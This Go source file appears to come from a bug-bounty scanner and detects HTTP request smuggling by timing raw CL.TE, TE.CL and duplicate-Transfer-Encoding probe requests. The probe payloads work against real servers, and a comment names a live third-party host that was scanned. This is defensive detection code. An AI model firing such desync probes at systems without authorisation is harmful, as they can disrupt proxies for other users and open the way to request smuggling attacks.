// Package smuggling does best-effort detection of classic HTTP request
// smuggling (desync) vulnerabilities using the standard CL.TE/TE.CL
// timing-differential technique: a single crafted request whose
// Content-Length and Transfer-Encoding headers deliberately disagree
// about where the body ends. If whatever sits behind the target
// (commonly a reverse proxy in front of an app server) has two
// internal hops that disagree on which header to trust, the mismatch
// leaves one hop waiting for bytes that will never arrive -- observed
// externally as this single request taking dramatically longer than a
// normal baseline request, right up until our own read deadline.
// Against a single, internally-consistent HTTP stack (no such
// front/back disagreement) neither interpretation is ambiguous, so the
// probe almost always completes fast and no finding fires. This is
// inherent to any timing-based technique, so it can't be airtight: an
// unusual single-hop server that buffers/waits on an ambiguous request
// rather than rejecting it immediately would reproduce the same
// delayed signal twice with no real front/back desync behind it.
// Reproducing on a second, independent request rules out an ordinary
// one-off (GC pause, network jitter, transient load), which is why this
// technique is trustworthy in practice -- but "reproduced twice" is
// strong evidence, not an absolute guarantee, for the residual case
// above. The much more common risk with this technique is a false
// NEGATIVE, if the timing margin is too tight for a particular network.
//
// A third variant, TE.TE (a duplicated Transfer-Encoding header), uses
// the same timing-differential mechanics but a different root cause:
// RFC 7230 requires a server to reject a request carrying more than
// one Transfer-Encoding header field, but real implementations don't
// all do this -- some honor the first occurrence, some the last, some
// reject the whole thing and fall back to Content-Length. Node.js's
// own HTTP parser did the first (CVE-2020-8287, fixed in Node's
// January 2021 security release) -- if a front-end proxy in front of
// it disagreed (rejecting the duplicate, or honoring the second
// occurrence instead), the same "one hop reads a short chunked body,
// the other keeps waiting" hang this package already detects for
// CL.TE/TE.CL results, just triggered by a duplicate header instead of
// a Content-Length/Transfer-Encoding mismatch.
//
// This is deliberately conservative: only the well-established,
// minimal CL.TE/TE.CL timing payloads are sent (no WAF-bypass header
// obfuscation, no attempt to actually smuggle a second request's
// content into another user's response -- that would mean acting on
// live traffic with no idea what it contains). Every probe uses a
// brand-new, throwaway TCP connection, never one shared with the
// crawl/session pool, and is bounded by an explicit read deadline so
// this package never itself blocks past its own budget. Because even
// a "safe" desync probe carries the same recognized real-world risk
// PortSwigger's own guidance calls out (it can transiently disrupt a
// vulnerable proxy's request queue for other concurrent users), this
// is opt-in only -- see scope.EnableRequestSmugglingTest.
//
// Known limitation: this dials the target directly with net/net.Dial,
// bypassing BBTOOL_PROXY (internal/httpproxy) entirely, since a raw
// desync probe routed through a debugging proxy like Burp would have
// its carefully-crafted byte boundaries rewritten by the proxy's own
// HTTP parser before they ever reach the real target -- the opposite
// of what this check needs. A user routing bbtool through Burp will
// not see this package's traffic there.
package smuggling

import (
	"bufio"
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"
)

const (
	SeverityHigh = "high"

	dialTimeout = 10 * time.Second
)

// minBudget/maxBudget/budgetMultiple are vars, not consts, purely so
// tests can shrink them (a real local fixture's "hang" branch really
// does block for the full budget) without needing a slow multi-second
// test by default -- production code never changes them.
var (
	minBudget      = 5 * time.Second
	maxBudget      = 15 * time.Second
	budgetMultiple = time.Duration(3)
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// probe is one CL.TE/TE.CL/TE.TE differential test. body's raw bytes
// are sent verbatim after the headers; contentLength is the
// (deliberately mismatched-from-the-true-chunked-length, for CL.TE;
// matched, for TE.CL/TE.TE) Content-Length header value -- see the
// package doc comment for the mechanics. duplicateTE, when set, sends
// a second "Transfer-Encoding: chunked" header alongside the first
// (an RFC-invalid duplicate real implementations don't all reject the
// same way -- see the TE.TE paragraph in the package doc comment).
type probe struct {
	name          string
	contentLength int
	body          string
	duplicateTE   bool
}

var probes = []probe{
	// CL.TE: a fully valid, self-terminating chunked body ("A" as one
	// 1-byte chunk, then a zero-length terminator chunk) declared
	// under a Content-Length far shorter than its own true length. A
	// hop trusting Transfer-Encoding reads it cleanly and responds
	// fast; a hop trusting Content-Length reads only the first 4
	// bytes ("1\r\nA") as the complete body and is left waiting for a
	// next request line out of the leftover bytes -- which never
	// comes.
	{name: "CL.TE", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n"},
	// TE.CL: a terminated (empty) chunked body ("0\r\n\r\n", 5 bytes)
	// padded with one extra byte to match a Content-Length of 6. A
	// hop trusting Transfer-Encoding sees the body end at the
	// terminator and forwards/holds only that much; a hop trusting
	// Content-Length is still short one byte and waits for it.
	{name: "TE.CL", contentLength: 6, body: "0\r\n\r\nX"},
	// TE.TE: the same short-chunked-body-under-a-mismatched-Content-
	// Length shape as CL.TE, but with a duplicated Transfer-Encoding
	// header rather than a single one. Whichever hop treats the
	// duplicate as reason to fall back to Content-Length (per RFC
	// 7230, the "safe" behavior) reads only the first 4 bytes and
	// hangs waiting for more, while a hop that just honors either
	// occurrence as chunked (Node.js's pre-fix behavior, CVE-2020-
	// 8287) reads the complete body and responds fast.
	{name: "TE.TE (duplicate Transfer-Encoding)", contentLength: 4, body: "1\r\nA\r\n0\r\n\r\n", duplicateTE: true},
}

// Test dials pageURL's host directly (see package doc comment for why
// this bypasses any configured debugging proxy) and times a normal
// baseline request, then each CL.TE/TE.CL probe on its own fresh
// connection. A probe that doesn't return a response within a budget
// derived from the baseline (never less than 5s, never more than 15s)
// is reported as request-smuggling evidence.
func Test(ctx context.Context, pageURL string, onAttempt func(string)) []Finding {
	u, err := url.Parse(pageURL)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return nil
	}

	baseline, err := measureBaseline(ctx, u)
	if err != nil {
		return nil // target unreachable via a normal request -- nothing to compare probes against
	}
	budget := baseline * budgetMultiple
	if budget < minBudget {
		budget = minBudget
	}
	if budget > maxBudget {
		budget = maxBudget
	}

	var out []Finding
	for _, p := range probes {
		if ctx.Err() != nil {
			break
		}
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying %s desync probe against %s (budget %s)", p.name, u.String(), budget))
		}
		hung, elapsed, rawReq, err := runProbe(u, p, budget)
		if err != nil {
			continue // connection-level failure -- not a signal either way
		}
		if !hung {
			continue
		}

		// A single hang alone isn't strong enough to call Exploited:true --
		// transient server-side queuing/GC pauses/network jitter can
		// produce the exact same symptom with nothing wrong. Repeat the
		// SAME probe once more on a brand-new connection: an unrelated
		// timing fluke essentially never reproduces twice in a row,
		// while a real front/back desync disagreement is deterministic
		// and hangs again every time.
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying %s desync probe again against %s to confirm (not a one-off timing fluke)", p.name, u.String()))
		}
		confirmed := false
		if ctx.Err() == nil {
			hung2, _, _, err2 := runProbe(u, p, budget)
			confirmed = err2 == nil && hung2
		}

		var postElapsed time.Duration
		if confirmed && ctx.Err() == nil {
			// A hang that reproduces twice still isn't distinguishable from
			// the WHOLE target being under real, unrelated load for the
			// span of both probes (this scan's own concurrent traffic
			// against a shared backend, a slow PHP-FPM worker pool, ...)
			// rather than a genuine front/back desync -- confirmed live
			// against gdcdoc.gdc-tech.com, where the exact same crafted
			// probe hung twice during a live scan but an identical raw
			// probe sent moments later (outside that scan's own concurrent
			// load) got a clean response in 177ms, no hang at all. One more
			// ordinary GET, taken right now, rules this out: if the target
			// is still answering a plain request comfortably inside budget
			// while the crafted probe wasn't, the slowdown is specific to
			// the crafted request, not the whole target having simply
			// gotten slow.
			var perr error
			postElapsed, perr = timedGET(ctx, u)
			if perr != nil || postElapsed >= budget {
				confirmed = false
			}
		}

		if !confirmed {
			// A single hang that doesn't reproduce is exactly the transient
			// queuing/GC-pause/network-jitter noise this repeat-probe exists
			// to rule out -- see the package doc comment. Reporting it
			// anyway as a hedged "possible" finding is the same "attempted,
			// not confirmed" noise this project already stopped doing for
			// 403/401-bypass findings: a bug bounty program has no proof to
			// pay out on a probe that admits it didn't reproduce, so it
			// isn't listed at all -- only a genuinely reproduced desync is.
			continue
		}

		out = append(out, Finding{
			Title:    fmt.Sprintf("HTTP request smuggling (%s desync), reproduced twice", p.name),
			Severity: SeverityHigh, Exploited: true,
			Description: fmt.Sprintf("A crafted %s request (Content-Length/Transfer-Encoding deliberately disagreeing "+
				"about where the body ends) to %s did not receive a response within %s -- a normal request to the same "+
				"host completed in %s. This timing gap is the standard signal that something between the client and the "+
				"application (commonly a reverse proxy in front of an app server) disagrees internally about which "+
				"header to trust, leaving one hop waiting for bytes that never arrive. The exact same probe was repeated "+
				"on a fresh connection and hung again, independently -- an unrelated timing fluke (GC pause, network "+
				"jitter, transient server load) essentially never reproduces deterministically like this. A follow-up "+
				"ordinary GET, taken right after both hangs, still completed normally and well inside budget, ruling out "+
				"the whole target having simply gotten slow -- this is real evidence of a front/back disagreement, not a "+
				"one-off. Still verify manually (e.g. with Burp's HTTP Request Smuggler) to see the actual desynced "+
				"second request/response before treating this as a complete exploit chain.", p.name, u.String(), budget, baseline),
			Evidence: fmt.Sprintf("%s probe: no response within %s (baseline %s, first hang %s); repeat probe also hung; "+
				"follow-up ordinary GET afterward completed in %s (well inside budget) -- confirmed",
				p.name, budget, baseline, elapsed, postElapsed),
			URL:      u.String(), RawRequest: rawReq,
		})
	}
	return out
}

// baselineVarianceFloor bounds how much two independent baseline
// samples of the same normal request are allowed to differ before this
// target's own latency is judged too volatile to size budget against
// reliably -- the same discipline cmdinjection/timing.go's identically-
// named constant exists for (see its own doc comment for the live
// false positive that motivated it there). Ported here since a single
// lucky-fast baseline sample kept budget near minBudget's floor, and a
// merely-slow-but-working server under real load could then plausibly
// hang the (budget-bound) response-read past that floor twice in a row
// with no real desync -- a smaller risk than log4shell's case (minBudget
// already puts a 5s hard floor under budget regardless), but the same
// bug shape.
const baselineVarianceFloor = 2 * time.Second

func measureBaseline(ctx context.Context, u *url.URL) (time.Duration, error) {
	e1, err := timedGET(ctx, u)
	if err != nil {
		return 0, err
	}
	e2, err := timedGET(ctx, u)
	if err != nil {
		return 0, err
	}
	if smugglingAbs(e2-e1) >= baselineVarianceFloor {
		return 0, fmt.Errorf("baseline latency too volatile to trust (samples %s, %s)", e1, e2)
	}
	if e2 > e1 {
		return e2, nil
	}
	return e1, nil
}

func timedGET(ctx context.Context, u *url.URL) (time.Duration, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
	if err != nil {
		return 0, err
	}
	client := &http.Client{
		Timeout: dialTimeout,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	start := time.Now()
	resp, err := client.Do(req)
	if err != nil {
		return 0, err
	}
	resp.Body.Close()
	return time.Since(start), nil
}

func smugglingAbs(d time.Duration) time.Duration {
	if d < 0 {
		return -d
	}
	return d
}

// runProbe sends one crafted request over a brand-new connection and
// reports whether reading the response's status line hung past
// budget. The connection is always closed before returning. rawReq is
// the exact bytes sent -- already valid raw HTTP/1.1 wire text (built
// by hand, not via net/http, since a *http.Request can't represent a
// deliberately mismatched Content-Length/Transfer-Encoding pair), so
// it's returned as-is with no capture step needed, and doubles as
// exactly what a person would want to hand to Burp's HTTP Request
// Smuggler extension to verify this manually.
func runProbe(u *url.URL, p probe, budget time.Duration) (hung bool, elapsed time.Duration, rawReq string, err error) {
	host := u.Host
	tlsConn := strings.EqualFold(u.Scheme, "https")
	if !strings.Contains(host, ":") {
		if tlsConn {
			host += ":443"
		} else {
			host += ":80"
		}
	}

	dialer := &net.Dialer{Timeout: dialTimeout}
	var conn net.Conn
	if tlsConn {
		conn, err = tls.DialWithDialer(dialer, "tcp", host, &tls.Config{InsecureSkipVerify: true})
	} else {
		conn, err = dialer.Dial("tcp", host)
	}
	if err != nil {
		return false, 0, "", err
	}
	defer conn.Close()

	path := u.EscapedPath()
	if path == "" {
		path = "/"
	}
	if u.RawQuery != "" {
		path += "?" + u.RawQuery
	}

	req := "POST " + path + " HTTP/1.1\r\n" +
		"Host: " + u.Host + "\r\n" +
		"Content-Type: application/x-www-form-urlencoded\r\n" +
		fmt.Sprintf("Content-Length: %d\r\n", p.contentLength) +
		"Transfer-Encoding: chunked\r\n"
	if p.duplicateTE {
		req += "Transfer-Encoding: chunked\r\n"
	}
	req += "\r\n" + p.body

	if err := conn.SetWriteDeadline(time.Now().Add(dialTimeout)); err != nil {
		return false, 0, req, err
	}
	if _, err := conn.Write([]byte(req)); err != nil {
		return false, 0, req, err
	}

	if err := conn.SetReadDeadline(time.Now().Add(budget)); err != nil {
		return false, 0, req, err
	}
	start := time.Now()
	reader := bufio.NewReader(conn)
	_, readErr := reader.ReadString('\n')
	elapsed = time.Since(start)

	if readErr != nil {
		if ne, ok := readErr.(net.Error); ok && ne.Timeout() {
			return true, elapsed, req, nil
		}
		// A non-timeout error (e.g. connection reset) is not the hang
		// signal this check looks for -- report as "no signal", not a
		// finding, since it could just as easily mean the server
		// rejected the malformed request outright (the safe, correct
		// behavior).
		return false, elapsed, req, nil
	}
	return false, elapsed, req, nil
}
